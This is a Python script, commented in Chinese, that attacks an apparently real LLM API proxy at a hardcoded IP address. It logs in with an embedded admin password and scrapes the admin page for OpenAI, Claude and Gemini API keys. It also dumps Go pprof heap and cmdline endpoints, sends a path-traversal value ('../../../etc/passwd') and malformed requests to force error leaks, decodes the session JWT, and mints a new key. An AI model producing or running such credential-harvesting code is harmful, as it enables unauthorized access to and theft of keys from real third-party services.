import requests, re, urllib3, json
urllib3.disable_warnings()
s=requests.Session();s.verify=False
BASE='http://106.15.58.163:18063'

# login
r=s.post(f'{BASE}/login',json={'username':'admin','password':'CmcC4dm1n5591'},timeout=10)
tok=r.json().get('token','')
auth={'Authorization':f'Bearer {tok}'}

# ====== 1. 搜 160KB 管理页面全文 ======
print('=== 1. /key/list HTML 全文搜索 ===')
r=s.get(f'{BASE}/key/list',headers=auth,timeout=15)
html=r.text
# 搜所有可能的 Key 格式
patterns={
    'sk- OpenAI':'sk-[A-Za-z0-9\-_+/=]{30,80}',
    'sk-ant- Claude':'sk-ant-[A-Za-z0-9\-_]{30,80}',
    'AIza Gemini':'AIza[A-Za-z0-9\-_]{30,40}',
    'JS变量赋值':'(?:apiKey|api_key|API_KEY|secret|token)\s*[:=]\s*["\']([^"\'\s]{20,120})["\']',
    'base64编码Key':'([A-Za-z0-9+/=]{40,})',
}
for label, pat in patterns.items():
    matches=list(set(re.findall(pat, html, re.I)))
    if matches:
        print(f'  [{label}] {len(matches)}:')
        for m in matches[:5]:
            print(f'    {m[:100]}')

# ====== 2. pprof 内存 dump ======
print('\n=== 2. /debug/pprof/ 系列 ===')
for ep in ['/debug/pprof/heap','/debug/pprof/goroutine','/debug/pprof/cmdline','/debug/pprof/symbol']:
    r=s.get(f'{BASE}{ep}',headers=auth,timeout=10)
    print(f'  {ep}: {r.status_code} {len(r.text)}b')
    if 'sk-' in r.text.lower() or 'api_key' in r.text.lower():
        keys=re.findall(r'sk-[A-Za-z0-9\-_+/=]{30,80}',r.text)
        if keys: print(f'    🔑 {keys[:3]}')

# ====== 3. 错误触发泄露 ======
print('\n=== 3. 错误触发 ===')
# 3a: 不存在的模型
r=s.post(f'{BASE}/v1/chat/completions',json={'model':'../../../etc/passwd','messages':[{'role':'user','content':'x'}]},headers={**auth},timeout=10)
print(f'  bad model: {r.status_code} {r.text[:200]}')

# 3b: 超长输入
r=s.post(f'{BASE}/v1/chat/completions',json={'model':'gpt-4o-mini','messages':[{'role':'user','content':'A'*100000}]},headers={**auth},timeout=10)
print(f'  huge input: {r.status_code} {r.text[:200]}')

# 3c: 空模型
r=s.post(f'{BASE}/v1/chat/completions',json={'model':'','messages':[{'role':'user','content':'x'}]},headers={**auth},timeout=10)
print(f'  empty model: {r.status_code} {r.text[:200]}')

# 3d: 非法 JSON
r=s.post(f'{BASE}/v1/chat/completions',data='{broken json',headers={**auth},timeout=10)
print(f'  bad json: {r.status_code} {r.text[:200]}')

# ====== 4. 响应头泄露 ======
print('\n=== 4. 响应头 ===')
r=s.post(f'{BASE}/v1/chat/completions',json={'model':'gpt-4o-mini','messages':[{'role':'user','content':'hi'}],'max_tokens':1},headers={**auth},timeout=15)
for k,v in r.headers.items():
    if any(x in k.lower() for x in ['openai','org','key','auth','proxy','x-','server']):
        print(f'  {k}: {v[:100]}')

# ====== 5. JWT 解码 ======
print('\n=== 5. JWT 内容 ===')
parts=tok.split('.')
if len(parts)==3:
    import base64
    for i,p in enumerate(parts[:2]):
        try:
            padded=p+'='*(4-len(p)%4)
            print(f'  Part {i}: {base64.urlsafe_b64decode(padded).decode()}')
        except:pass

# ====== 6. 生成 Key 端点 ======
print('\n=== 6. /key/generate ===')
r=s.post(f'{BASE}/key/generate',json={'key_alias':'test','models':['gpt-4o-mini'],'max_budget':1},headers={**auth,'Content-Type':'application/json'},timeout=10)
print(f'  {r.status_code}: {r.text[:300]}')

print('\nDone.')
